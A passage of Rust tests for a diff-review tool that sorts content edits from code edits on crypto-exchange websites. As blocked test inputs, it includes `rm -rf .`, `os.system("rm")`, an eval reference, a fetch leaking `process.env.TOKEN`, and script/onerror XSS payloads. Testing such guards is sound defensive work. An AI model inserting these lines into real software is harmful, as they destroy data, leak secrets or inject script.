        std::fs::write(dir.join("scripts/check.mjs"), "import { rules } from './rules.mjs';").unwrap();
        let b = build_scripts(&dir, &["npm run check".into()]).unwrap();
        assert_eq!(b, vec!["check.mjs".to_string(), "postbuild.mjs".to_string(), "rules.mjs".to_string()]);
        // dzpto：内容模块的注释里提到截图脚本（「由 scripts/capture-shots.mjs 生成」）不是调用，不算构建会跑到
        std::fs::write(dir.join("scripts/capture-shots.mjs"), "export const shots = [];").unwrap();
        std::fs::write(dir.join("scripts/rules.mjs"), "// Written by scripts/capture-shots.mjs\n/*\n * see capture-shots.mjs\n */\nexport const rules = {};").unwrap();
        assert!(!build_scripts(&dir, &["npm run check".into()]).unwrap().contains(&"capture-shots.mjs".to_string()));
        std::fs::write(dir.join("scripts/rules.mjs"), "import { shots } from './capture-shots.mjs';").unwrap();
        assert!(build_scripts(&dir, &["npm run check".into()]).unwrap().contains(&"capture-shots.mjs".to_string()), "真 import 的照样算");
        std::fs::write(dir.join("scripts/rules.mjs"), "export const rules = {};").unwrap();
        let b: &'static [String] = Box::leak(b.into_boxed_slice());
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: Some(b), deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let d = |file: &str, line: &str| format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -39 +39,2 @@\n+{line}\n");
        // 放截图用的辅助脚本里加一条说明文字：放行
        assert!(verdict(&d("scripts/place-shots.mjs", "  'binance-register-form': '币安网页版注册首屏（2026 年 11 月）',"), &r).is_empty());
        // 加的是代码、或者是构建 / 检查会跑的脚本：照样拦，原因分开说
        let why = |diff: &str, r: &Rules| verdict(diff, r).into_iter().map(|b| b.text).collect::<Vec<_>>().join("；");
        assert!(why(&d("scripts/place-shots.mjs", "  await rm(dir, { recursive: true });"), &r).contains("辅助脚本改了代码"));
        assert!(why(&d("scripts/rules.mjs", "  'min': '0',"), &r).contains("构建 / 检查 / 部署会跑到的脚本"));
        assert!(why(&d("scripts/place-shots.mjs", "  'a': 'b',"), &Rules { build_scripts: None, ..r }).contains("服务端代码不自动改"));
        // cligx：截图清单里用 `${B}` 拼帮助中心网址的一行：放行；插表达式、调用、带标签的模板串照样拦
        assert!(verdict(&d("scripts/shots.config.mjs", "  { id: 'binance-withdraw-reactivate-faq', url: `${B}/support/faq/detail/360038583951`, alt: '币安帮助中心', caption: '如何解禁提现' },"), &r).is_empty());
        for bad in ["  { url: `${B + x}/a` },", "  { url: `${f()}` },", "  { url: `${B}${await x}` },", "  { url: run`x` },", "  { url: `${B` },"] {
            assert!(why(&d("scripts/shots.config.mjs", bad), &r).contains("辅助脚本改了代码"), "{bad}");
        }
        // scneo：截图脚本读的 pages.tsv 加三行（名称、网址、等待毫秒）：表格数据，放行；构建会读的表格照样拦
        assert!(verdict(&d("scripts/screenshots/pages.tsv", "nov-d-okx-help-withdraw-app\thttps://www.okx.com/zh-hans/help/how-do-i-make-a-withdrawal-app\t9000"), &r).is_empty());
        // chainvar：Python 截图脚本里的一行元组数据：放行；调用、构建会跑的 Python 脚本照样拦
        let py = "    \"learn/stablecoins\": [(\"tether-transparency\", \"Tether 官网的透明度页面\", \"https://tether.to/en/transparency/\", 1)],";
        assert!(verdict(&d("scripts/insert-screenshots.py", py), &r).is_empty(), "{:?}", why(&d("scripts/insert-screenshots.py", py), &r));
        for bad in ["    \"a\": [run(\"x\")],", "    \"a\": [(\"x\")()],", "    \"a\": [(os.system(\"rm\"))],", "import os"] {
            assert!(why(&d("scripts/insert-screenshots.py", bad), &r).contains("辅助脚本改了代码"), "{bad}");
        }
        let mut b2 = b.to_vec();
        b2.push("insert-screenshots.py".into());
        assert!(why(&d("scripts/insert-screenshots.py", py), &Rules { build_scripts: Some(&b2), ..r }).contains("构建 / 检查 / 部署会跑到的脚本"));
        b2.push("pages.tsv".into());
        assert!(why(&d("scripts/pages.tsv", "a\tb"), &Rules { build_scripts: Some(&b2), ..r }).contains("构建 / 检查 / 部署会跑到的脚本"));
        // vsvar：make-og.mjs 把一行写完的对照表调用拆成每组一行，再加几组对照词：调用没变，只动了表里的数据，放行
        let og = |old: &str, new: &[&str]| format!("diff --git a/scripts/make-og.mjs b/scripts/make-og.mjs\n--- a/scripts/make-og.mjs\n+++ b/scripts/make-og.mjs\n@@ -15 +15,{} @@\n-{old}\n{}\n", new.len(), new.iter().map(|l| format!("+{l}")).collect::<Vec<_>>().join("\n"));
        let old = "const twFix = OpenCC.CustomConverter([['賬戶', '帳戶'], ['平臺', '平台']]);";
        let split = ["const twFix = OpenCC.CustomConverter([", "  ['賬戶', '帳戶'],", "  ['平臺', '平台'],", "  ['臺灣', '台灣'], // 繁体习惯", "]);"];
        assert!(verdict(&og(old, &split), &r).is_empty(), "{}", why(&og(old, &split), &r));
        // 调用、参数里的字符串、下标、变量引用变了：照样拦
        for bad in [
            ["const twFix = OpenCC.Converter([", "  ['賬戶', '帳戶'],", "]);"],
            ["const twFix = OpenCC.CustomConverter([", "  ['賬戶', x],", "]);"],
            ["const twFix = OpenCC.CustomConverter([", "  [run('a'), '帳戶'],", "]);"],
            ["const twFix = OpenCC.CustomConverter([['a', 'b']], ", "  globalThis['eval'],", ");"],
        ] {
            assert!(why(&og(old, &bad), &r).contains("辅助脚本改了代码"), "{bad:?}");
        }
        let exec = |a: &str| format!("diff --git a/scripts/x.mjs b/scripts/x.mjs\n--- a/scripts/x.mjs\n+++ b/scripts/x.mjs\n@@ -1 +1 @@\n-exec('ls', [['a']]);\n+exec('{a}', [['a']]);\n");
        assert!(why(&exec("rm -rf ."), &r).contains("辅助脚本改了代码"), "调用里的字符串不算数据");
        // 两段改动之间挪代码：每段单独比，照样拦
        let moved = "diff --git a/scripts/x.mjs b/scripts/x.mjs\n--- a/scripts/x.mjs\n+++ b/scripts/x.mjs\n@@ -1 +1 @@\n-run();\n+check();\n@@ -9 +9 @@\n-check();\n+run();\n";
        assert!(why(moved, &r).contains("辅助脚本改了代码"));
        // dzpto：文章写在 src/content/hans/guides.js 里，生成 llms.txt 的构建脚本 import 它。只加数据行：按内容算；加代码照样拦
        b2.push("guides.js".into());
        assert!(verdict(&d("src/content/hans/guides.js", "    title: \"OKX 和币安手续费差多少\","), &Rules { build_scripts: Some(&b2), ..r }).is_empty());
        assert!(why(&d("src/content/hans/guides.js", "    title: process.env.X,"), &Rules { build_scripts: Some(&b2), ..r }).contains("构建 / 检查 / 部署会跑到的脚本"));
        // 文章模块开头的字符串常量：数据；拼了别的东西的照样拦
        assert!(verdict(&d("src/content/hans/guides.js", "const description = \"OKX 永续合约资金费率几点收？\";"), &Rules { build_scripts: Some(&b2), ..r }).is_empty());
        for bad in ["const description = \"a\" + process.env.X;", "const description = `${x}`;", "const description = f(\"a\");"] {
            assert!(why(&d("src/content/hans/guides.js", bad), &Rules { build_scripts: Some(&b2), ..r }).contains("构建 / 检查 / 部署会跑到的脚本"), "{bad}");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn go_sites_without_package_json_find_the_deploy_chain_and_shot_entries_are_data() {
        // ngneo：Go 站没有 package.json，检查是 make test，部署是 ./scripts/publish-production.sh publish，
        // 它再调 "$root_dir/scripts/build-linux.sh"、后者调 snapshot-db.py；截图脚本只在手动 make shots 时跑
        let dir = std::env::temp_dir().join(format!("pilot-gochain-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("scripts")).unwrap();
        std::fs::write(dir.join("Makefile"), ".PHONY: test shots\ntest:\n\tgo test ./...\n\nshots:\n\tnode scripts/build-shots.mjs\n").unwrap();
        std::fs::write(dir.join("scripts/publish-production.sh"), "#!/bin/sh\n\"$root_dir/scripts/build-linux.sh\" \"$arch\"\n").unwrap();
        std::fs::write(dir.join("scripts/build-linux.sh"), "#!/bin/sh\npython3 \"$root_dir/scripts/snapshot-db.py\" a b\n").unwrap();
        for f in ["build-shots.mjs", "snapshot-db.py", "build-fonts.py"] {
            std::fs::write(dir.join("scripts").join(f), "x\n").unwrap();
        }
        let b = build_scripts(&dir, &["make test".into(), "./scripts/publish-production.sh publish".into()]).unwrap();
        assert_eq!(b, vec!["build-linux.sh", "publish-production.sh", "snapshot-db.py"]);
        // make 的目标在 Makefile 里找不到：查不清，None
        assert!(build_scripts(&dir, &["make deploy-all".into()]).is_none());
        let _ = std::fs::remove_dir_all(&dir);

        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: Some(&b), deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let d = |file: &str, body: &str| format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -165,2 +165,9 @@\n return [1, 2];` }},\n{}];\n", body.lines().map(|l| format!("+{l}\n")).collect::<String>());
        // 截图清单新加两张图：每张的 js 是交给浏览器在要截的网页里执行的一段文字
        let shot = "  // The region notice is hidden, never clicked through.\n  { key: \"hashkey-fees\", url: \"https://www.hashkey.com/zh-TW/support-fee\", lang: \"zh-TW\", ...desktop, wait: 9000, js: `\nall('不向您的司法管轄區提供服務').forEach(e => hideUp(e, cs => cs.position === 'fixed'));\nconst a = h1.getBoundingClientRect();\nreturn [a.left - 16, a.top + scrollY - 16, 1060, 400];` },";
        assert!(verdict(&d("scripts/build-shots.mjs", shot), &r).is_empty(), "{:?}", verdict(&d("scripts/build-shots.mjs", shot), &r).iter().map(|b| &b.text).collect::<Vec<_>>());
        // 照旧拦：字符串里插脚本这边的值、字符串外面写代码、改的是部署链上的脚本
        assert!(!verdict(&d("scripts/build-shots.mjs", "  { key: \"x\", js: `\nfetch('${process.env.TOKEN}')` },"), &r).is_empty());
        assert!(!verdict(&d("scripts/build-shots.mjs", "  { key: \"x\", js: `a` },\nawait run(`\nx`);"), &r).is_empty());
        assert!(!verdict(&d("scripts/snapshot-db.py", "X = 1"), &r).is_empty());
        // 字符串开头在没改的行里（改的是已有那张图的 js 中间）：查不清是不是字符串里面，按代码拦
        let mid = "diff --git a/scripts/build-shots.mjs b/scripts/build-shots.mjs\n--- a/scripts/build-shots.mjs\n+++ b/scripts/build-shots.mjs\n@@ -1,3 +1,4 @@\n  { key: \"a\", js: `\n+document.title = 'x';\n done();` },\n";
        assert!(!verdict(mid, &r).is_empty());
    }

    #[test]
    fn new_named_placeholders_passed_by_every_caller_count_as_content() {
        // excxh：资金费率币对页标题加上币对和主要交易所，fund.title 从「{base} … {n}」改成「{pair} … {top} ({n} …)」，
        // 同一次改动里 build_pages.go 调用时传了 pair / top
        let diff = "diff --git a/site/i18n/en.json b/site/i18n/en.json\n--- a/site/i18n/en.json\n+++ b/site/i18n/en.json\n@@ -102,2 +102,2 @@\n- \"fund.title\": \"{base} funding rate today: compare {n} exchanges\",\n+ \"fund.title\": \"{pair} perpetual funding rate on {top} ({n} exchanges)\",\n";
        assert_eq!(locale_placeholder_keys(diff), vec!["fund.title".to_string()]);
        let go = "\t\t\ttitle := t.S(\"fund.title\", \"base\", label, \"pair\", pair, \"top\", strings.Join(top, \", \"), \"n\", float64(s.KnownN))\n";
        let uses = |text: &str| key_uses("internal/site/build_pages.go", text, "fund.title").into_iter().map(|c| ("fund.title".to_string(), c)).collect::<Vec<_>>();
        let r = |u: &'static [(String, String)]| Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: u, kept: &[], max_lines: None };
        let ok: &'static [(String, String)] = Box::leak(uses(go).into_boxed_slice());
        assert!(verdict(diff, &r(ok)).is_empty(), "{:?}", verdict(diff, &r(ok)).iter().map(|b| &b.text).collect::<Vec<_>>());
        // 别处还有一处老调用没传 pair / top：拦
        let both: &'static [(String, String)] = Box::leak(uses(&format!("{go}\t\tName: t.S(\"fund.title\", \"base\", label, \"n\", float64(sym.KnownN)),\n")).into_boxed_slice());
        assert!(verdict(diff, &r(both)).iter().any(|b| b.text.contains("占位符")));
        // 找不到调用（键是拼出来的）：拦
        assert!(verdict(diff, &r(&[])).iter().any(|b| b.text.contains("占位符")));
        // 光有个叫 top 的变量当值传，不算传了 top
        assert!(!passes_name("\"fund.title\", \"pair\", top, \"n\", n", "top"));
        // JS 的写法：对象里写 name: 值、对象简写
        assert!(passes_name("'fund.title', { pair: p, top, n })", "top") && passes_name("'fund.title', { pair: p, top, n })", "pair"));
        assert!(!passes_name("'fund.title', { n })", "pair"));
        // 位置占位符（%s、{0}）变了照旧拦，键 / 调用片段只认翻译文件之外的代码
        assert!(!placeholders_supplied("k", &["%s".into()], &["%d".into()], &[("k".into(), "\"k\", \"x\", 1".into())]));
        assert!(key_uses("site/i18n/en.json", " \"fund.title\": \"x\",", "fund.title").is_empty());
        // 只去掉了占位符（传了不用）：放行
        assert!(placeholders_supplied("k", &["{base}".into(), "{n}".into()], &["{n}".into()], &[]));
    }

    #[test]
    fn set_html_of_a_fixed_html_string_written_in_the_same_file_is_content() {
        // udneo：合约计算器页在工具下面加说明，说明写成同一文件里的一段固定 HTML，用 <Fragment set:html={guide} /> 放进页面
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let d = |body: &str| format!("diff --git a/src/views/Calc.astro b/src/views/Calc.astro\n--- a/src/views/Calc.astro\n+++ b/src/views/Calc.astro\n@@ -10,0 +11,9 @@\n{}", body.lines().map(|l| format!("+{l}\n")).collect::<String>());
        let ok = "const fees = href(locale, '/posts/binance-vs-okx-fees/');\nconst guide = z(`\n<h2>强平价格怎么算？</h2>\n<p>两家的详细对比见 <a href=\"${fees}\">手续费对比</a>。</p>\n`);\n---\n<article class=\"prose\">\n  <Fragment set:html={guide} />\n</article>";
        let b = verdict(&d(ok), &r);
        assert!(b.is_empty(), "{:?}", b.iter().map(|b| &b.text).collect::<Vec<_>>());
        // 一行写完的、React 的写法也认
        assert!(verdict(&d("const intro = '<p>说明</p>';\n---\n<div set:html={intro} />"), &r).is_empty());
        assert!(verdict(&d("const intro = \"<p>说明</p>\";\nexport default () => <div dangerouslySetInnerHTML={{ __html: intro }} />;"), &r).is_empty());
        let html = |s: &str| verdict(&d(s), &r).iter().any(|b| b.text.contains("直接插入 HTML"));
        // 照旧拦：HTML 里有脚本 / 事件，插了读请求的值、表达式、没在这次定义的变量，值不是字面量，定义两次，set:html 里写表达式
        assert!(!verdict(&d("const g = `<p>x</p>\n<script>alert(1)</script>`;\n---\n<Fragment set:html={g} />"), &r).is_empty());
        assert!(!verdict(&d("const g = `<img src=x onerror=alert(1)>`;\n---\n<Fragment set:html={g} />"), &r).is_empty());
        assert!(html("const q = Astro.url.searchParams.get('q');\nconst g = `<p>${q}</p>`;\n---\n<Fragment set:html={g} />"));
        assert!(html("const g = `<p>${a + b}</p>`;\n---\n<Fragment set:html={g} />"));
        assert!(html("const g = `<p>${post.body}</p>`;\n---\n<Fragment set:html={g} />"));
        assert!(html("const g = `<p>${old}</p>`;\n---\n<Fragment set:html={g} />"));
        assert!(html("const g = marked(post.body);\n---\n<Fragment set:html={g} />"));
        assert!(html("const g = '<p>a</p>';\nconst g = '<p>b</p>';\n---\n<Fragment set:html={g} />"));
        assert!(html("<Fragment set:html={post.body} />"));
        assert!(html("<Fragment set:html={render(g)} />"));
    }

    #[test]
    fn content_json_inside_server_dirs_counts_as_content() {
        // excxg：Go 站的指南写在 internal/site/content/guides.json，embed 进二进制。扩写一篇：替换 57 行、新加 173 行，
        // 原来按代码算「改动 444 行」超了上限；JSON 只改数据行按内容算：替换的行算改动，多出来的算新内容
        let old: String = (0..57).map(|i| format!("-          \"旧段落 {i}\",\n")).collect();
        let new: String = (0..173).map(|i| format!("+          \"新段落 {i}，[礼品卡提示已被兑换](/guides/gift-card/)\",\n")).collect();
        let fig = "+          {\n+            \"src\": \"images/shots/steam-code-currency.webp\",\n+            \"width\": 1280,\n+            \"source_url\": \"https://help.steampowered.com/en/faqs/view/78E3\"\n+          },\n";
        let d = |f: &str| format!("diff --git a/{f} b/{f}\n--- a/{f}\n+++ b/{f}\n@@ -1,57 +1,178 @@\n{old}{new}{fig}");
        for code in ["all", "review"] {
            let r = Rules { tier: "standard", code, allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
            let b = verdict(&d("internal/site/content/guides.json"), &r);
            assert!(b.is_empty(), "代码设置 {code}：{:?}", b.iter().map(|b| &b.text).collect::<Vec<_>>());
        }
        let r = Rules { tier: "standard", code: "review", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        // 内容目录外的 JSON（站点配置）、依赖清单照旧
        assert!(!verdict(&d("internal/site/config/site.json"), &r).is_empty());
        assert!(!verdict(&d("content/package.json"), &r).is_empty());
        // 混了不是数据的行：照旧按代码算
        let bad = format!("diff --git a/internal/site/content/guides.json b/internal/site/content/guides.json\n--- a/x\n+++ b/x\n@@ -1 +1 @@\n-  \"a\": 1,\n+  \"a\": require(\"x\"),\n");
        assert!(!verdict(&bad, &r).is_empty());
    }

    #[test]
    fn json_in_scripts_only_blocks_when_the_build_reads_it() {
        let dir = std::env::temp_dir().join(format!("pilot-script-json-{}", std::process::id()));
        std::fs::create_dir_all(dir.join("scripts")).unwrap();
        std::fs::create_dir_all(dir.join("src/data")).unwrap();
        std::fs::write(dir.join("package.json"), r#"{"scripts":{"build":"node scripts/build.mjs --list scripts/args.json","shots":"node scripts/capture.mjs"}}"#).unwrap();
        std::fs::write(dir.join("scripts/build.mjs"), "const a = new URL('./read.json', import.meta.url); const b = new URL('../src/data/fees.json', import.meta.url);").unwrap();
        std::fs::write(dir.join("scripts/capture.mjs"), "const a = new URL('./screenshots.json', import.meta.url);").unwrap();
        for f in ["scripts/read.json", "scripts/args.json", "scripts/screenshots.json", "src/data/fees.json"] {
            std::fs::write(dir.join(f), "[]").unwrap();
        }
        let b = build_scripts(&dir, &[]).unwrap();
        assert_eq!(b, vec!["args.json".to_string(), "build.mjs".to_string(), "read.json".to_string()]);
        let b: &'static [String] = Box::leak(b.into_boxed_slice());
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: Some(b), deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let d = |file: &str, lines: &[&str]| format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -366 +366,{} @@\n{}\n", lines.len(), lines.iter().map(|l| format!("+{l}")).collect::<Vec<_>>().join("\n"));
        // vsvar 登记截图来源的那几行：只有截图工具读，放行
        let shots = ["  },", "  {", "    \"id\": \"binance-eth-staking\",", "    \"slug\": \"crypto-staking\",", "    \"url\": \"https://www.binance.com/zh-CN/eth2\",", "    \"wait\": 10000,", "    \"hide\": [", "      \"[class*='modal' i]\"", "    ]"];
        assert!(verdict(&d("scripts/screenshots.json", &shots), &r).is_empty(), "{:?}", verdict(&d("scripts/screenshots.json", &shots), &r));
        // 构建读到的（脚本里读、命令行传进去）、配置文件、读不到 package.json：照样拦
        for f in ["scripts/read.json", "scripts/args.json", "scripts/package.json", "scripts/tsconfig.json"] {
            assert!(!verdict(&d(f, &["  \"a\": 1,"]), &r).is_empty(), "{f}");
        }
        assert!(!verdict(&d("scripts/screenshots.json", &shots), &Rules { build_scripts: None, ..r }).is_empty());
        // 构建读到的 JSON 不在 scripts/ 里：不算构建脚本，和以前一样
        assert!(!b.iter().any(|n| n == "fees.json"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn edits_to_documents_from_the_content_api_always_wait_for_you() {
        let d = "diff --git a/.pilot/content/en-posts-x.json b/.pilot/content/en-posts-x.json\n--- a/.pilot/content/en-posts-x.json\n+++ b/.pilot/content/en-posts-x.json\n@@ -1 +1 @@\n-  \"title\": \"旧\",\n+  \"title\": \"新\",\n";
        let r = verdict(d, &Rules { tier: "open", code: "all", allow: &["content_api".to_string()], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None });
        assert_eq!(r.iter().map(|b| b.kind).collect::<Vec<_>>(), vec!["content_api"], "content_api 一直带着当标记，放不放行由 content_auto 决定");
        // 只改了文档：标准 / 放开自动写入，稳妥留给你；还改了站点代码的留给你（正文写入和代码上线是两步）
        assert!(content_auto(d, "standard") && content_auto(d, "open") && !content_auto(d, "strict"));
        let media = "diff --git a/.pilot/media/a.png b/.pilot/media/a.png\nnew file mode 100644\nBinary files /dev/null and b/.pilot/media/a.png differ\n";
        assert!(content_auto(&format!("{d}{media}"), "standard"), "blockvar：AI 截的图放在 .pilot/media/，不上线");
        assert!(!content_auto(&format!("{d}diff --git a/web/x.html b/web/x.html\n--- a/web/x.html\n+++ b/web/x.html\n@@ -1 +1 @@\n-a\n+b\n"), "standard"));
        assert!(!content_auto(media, "standard"), "没改文档的不算");
        // 文档照别的规则判：推荐链接、内部说明、改网址 / 下架
        let doc = |minus: &[&str], plus: &[&str]| {
            let body: String = minus.iter().map(|l| format!("-{l}\n")).chain(plus.iter().map(|l| format!("+{l}\n"))).collect();
            format!("diff --git a/.pilot/content/zh-posts-x.json b/.pilot/content/zh-posts-x.json\n--- a/.pilot/content/zh-posts-x.json\n+++ b/.pilot/content/zh-posts-x.json\n@@ -1 +1 @@\n{body}")
        };
        let std = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let others = |d: &str| verdict(d, &std).into_iter().filter(|b| b.kind != "content_api").map(|b| b.text).collect::<Vec<_>>();
        assert!(others(&doc(&["  \"body_html\": \"<p>旧的</p>\","], &["  \"body_html\": \"<p>币安现货普通用户 0.1%</p>\","])).is_empty());
        assert!(others(&doc(&["  \"body_html\": \"<p>旧的</p>\","], &["  \"body_html\": \"<p>去 <a href=\\\"https://accounts.binance.com/register?ref=ABC123\\\">注册</a></p>\","])).iter().any(|t| t.contains("推荐")));
        assert!(others(&doc(&["  \"lead\": \"旧\","], &["  \"lead\": \"TODO 补数据\","])).iter().any(|t| t.contains("内部说明")));
        assert!(others(&doc(&["  \"body_html\": \"<p>a</p>\","], &["  \"body_html\": \"<p>a</p><script>alert(1)</script>\","])).iter().any(|t| t.contains("页面里")));
        assert!(others(&doc(&["  \"path\": \"/zh/posts/x/\","], &["  \"path\": \"/zh/posts/y/\","])).iter().any(|t| t.contains("改了 path")));
        // blockvar：改英文页时顺手取出中文页一起改，文档是新文件：网址和取出来时线上的一样，不算改网址；借新文件把页面挪走的照样拦
        let pulled = |path: &str| doc(&[], &["  \"canonical_url\": \"https://blockvar.com/zh/posts/x/\",", &format!("  \"path\": \"{path}\","), "  \"lang\": \"zh\",", "  \"slug\": \"x\",", "  \"source_url\": \"https://blockvar.com/zh/posts/x/\",", "  \"status\": \"published\","]);
        assert!(others(&pulled("/zh/posts/x/")).is_empty(), "{:?}", others(&pulled("/zh/posts/x/")));
        assert!(others(&pulled("/zh/posts/y/")).iter().any(|t| t.contains("改了 path")));
        assert!(others(&doc(&[], &["  \"path\": \"/zh/posts/new/\",", "  \"status\": \"published\","])).is_empty(), "新写的页面没有 source_url");
        assert!(others(&doc(&[], &["  \"path\": \"/zh/posts/new/\",", "  \"robots\": \"noindex\","])).iter().any(|t| t.contains("改了 robots")));
        assert!(others(&doc(&["  \"status\": \"published\","], &["  \"status\": \"draft\","])).iter().any(|t| t.contains("改了 status")));
        assert!(others(&doc(&["  \"status\": \"draft\","], &["  \"status\": \"published\","])).is_empty(), "把草稿发布出去是正常任务");
        assert!(others(&doc(&["  \"robots\": \"index, follow\","], &["  \"robots\": \"noindex\","])).iter().any(|t| t.contains("改了 robots")));
        assert!(others(&doc(&["  \"modified_at\": \"2026-10-09T03:34:44Z\","], &["  \"modified_at\": \"2026-11-23T00:00:00Z\","])).is_empty());
        // 质检拿到的是标题和去掉标签的正文
        let src = r#"{"title": "币安手续费是多少", "description": "现货 0.1%", "lead": "按官方费率页核对", "body_html": "<h2>现货</h2><p>挂单 0.1%</p><ul><li>BNB 抵扣</li></ul>", "path": "/zh/posts/x/"}"#;
        let (title, text) = page_prose(src, 2000);
        assert_eq!(title, "币安手续费是多少");
        assert_eq!(text, "description: 现货 0.1%\nlead: 按官方费率页核对\n现货\n挂单 0.1%\nBNB 抵扣\n");
        let big = doc(&["  \"body_html\": \"<p>旧</p>\","], &[&format!("  \"body_html\": \"<p>{}</p>\",", "币安手续费的算法".repeat(40))]);
        assert_eq!(content_page_files(&big), vec![(".pilot/content/zh-posts-x.json".to_string(), false)], "改了大段正文的文档要质检");
        // .pilot/ 下别的记录照旧不算改动
        assert!(managed_verdict("diff --git a/.pilot/site.md b/.pilot/site.md\n--- a/.pilot/site.md\n+++ b/.pilot/site.md\n@@ -1 +1 @@\n-a\n+b\n", true, 0, "all", &[]).is_empty());
    }

    #[test]
    fn text_in_tests_is_not_page_prose() {
        let want = "\t\t\ttitle: \"USDT 提币手续费对比：两家交易所按网络对比，附最低提币数量和近期费用调整\",\n".repeat(20);
        let d = |f: &str| format!("diff --git a/{f} b/{f}\n--- a/{f}\n+++ b/{f}\n@@ -1 +1,20 @@\n{}", want.lines().enumerate().map(|(i, l)| format!("+{}\n", l.replace("两家", &format!("{i} 家")))).collect::<String>());
        for f in ["internal/web/server_test.go", "src/lib/fees.test.ts", "tests/pages.py", "web/__tests__/a.js"] {
            assert!(content_code_prose(&d(f)).is_empty(), "{f}");
        }
        for f in ["internal/web/i18n.go", "src/lib/latest.ts", "src/contest.ts"] {
            assert_eq!(content_code_prose(&d(f)).len(), 1, "{f}");
        }
    }

    #[test]
    fn a_referral_code_is_searched_by_the_code_itself() {
        let t = tempfile::tempdir().unwrap();
        let git = |a: &[&str]| std::process::Command::new("git").args(a).current_dir(t.path()).status().unwrap().success();
        assert!(git(&["init", "-q"]));
        std::fs::write(t.path().join("a.html"), "用邀请码 BNB6669 注册\n去 /go/okx\n").unwrap();
        assert!(git(&["add", "."]) && git(&["-c", "user.name=t", "-c", "user.email=t@example.org", "commit", "-qm", "x"]));
        let has = |a: &str| { let mut v = money_grep(a); v.extend(["HEAD", "--"]); git(&v) };
        assert_eq!(money_atoms("填写邀请码 BNB6669，享返现"), vec!["邀请码BNB6669"]);
        assert!(has("邀请码BNB6669") && has("推荐码BNB6669") && has("/go/okx"));
        // 别人的码、只是包含关系的码照样算新的
        assert!(!has("邀请码ABCD1234") && !has("邀请码BNB666") && !has("邀请码BNB66691") && !has("/go/bybit"));
    }

    #[test]
    fn prose_written_into_code_files_is_found_for_the_quality_check() {
        // Go 内容文件里的字符串：正文留下，标识符、短字符串、格式串不要
        assert_eq!(literal_prose("\t\t\tHeading:   \"香港持牌虚拟资产交易所名单与查询方法\","), "香港持牌虚拟资产交易所名单与查询方法");
        assert_eq!(literal_prose("\tw.Header().Set(\"Content-Type\", \"text/plain; charset=utf-8\")"), "");
        assert_eq!(literal_prose("\treturn l.T(\"fees.title.venue\", heading)"), "");
        // 语言包 JSON：键不要，值要；转义的引号和换行处理掉
        assert_eq!(literal_prose("  \"fees.desc\": \"Maker fees start at {0} and taker at {1}, so a \\\"$10,000\\\" order costs {2}.\","), "Maker fees start at {0} and taker at {1}, so a \"$10,000\" order costs {2}.");
        // 模板里的指令不算正文
        assert_eq!(strip_template_tags("<p>{{ .Lede }} 本页最后更新：{{ .Updated | date }}</p>").trim(), "<p>  本页最后更新： </p>");
        // 给质检看的：输出数据的指令留成数据位，控制指令去掉
        assert_eq!(template_slots("<p>{{ .Lede }} 本页最后更新：{{ .Updated | date }}</p>"), "<p>〔Lede〕 本页最后更新：〔Updated〕</p>");
        assert_eq!(
            template_slots("本站 {{.AsOf}} 查到：{{$c.Symbol}}/{{.Quote}} 在 {{len .Exchanges}} 家上线：{{range $j, $e := .Exchanges}}{{if $j}}、{{end}}<a href=\"/exchange/{{$e.ID}}/\">{{$e.Name}}</a>{{end}}。"),
            "本站 〔AsOf〕 查到：〔Symbol〕/〔Quote〕 在 〔Exchanges 数〕 家上线：  、 <a href=\"/exchange/〔ID〕/\">〔Name〕</a> 。"
        );
        assert_eq!(template_slots("费率 {{fee \"binance\" \"spot_maker\"}}，核对：{{checked \"binance\"}}（{{year}}）"), "费率 〔fee binance spot_maker〕，核对：〔checked binance〕（〔year〕）");
        let (title, body) = page_prose("title: 币安和欧易哪个好（{{year}}）\ndescription: 对比\npublished: 2026-10-01\norder: 1\n---\n**结论**：两家都注册。\n", 1000);
        assert_eq!(title, "币安和欧易哪个好（〔year〕）", "没有开头 --- 的 frontmatter 也认得出");
        assert_eq!(body, "**结论**：两家都注册。\n");
        assert_eq!(page_prose("Note: 这是正文第一段\n还是正文\n---\n后面", 1000).1.lines().next(), Some("Note: 这是正文第一段"), "正文里出现冒号不当 frontmatter");
        // frontmatter 带上字段名：更新记录不会被当成写给编辑的话
        let (_, b) = page_prose("---\ntitle: \"How to sign up\"\nauthor: IEPTO Editorial\nchanges: 2026-11-19 — Added mobile app sign-up steps\n---\nBody text here.\n", 1000);
        assert!(b.contains("author: IEPTO Editorial\nchanges: 2026-11-19 — Added mobile app sign-up steps\n"), "{b}");
        assert_eq!(template_slots("<h3>{{phrases $q.Q}}</h3>{{- else -}}{{/* 注释 */}}{% if x %}{{ item.title }}{{ \"原样\" }}"), "<h3>〔Q〕</h3>   〔title〕原样");

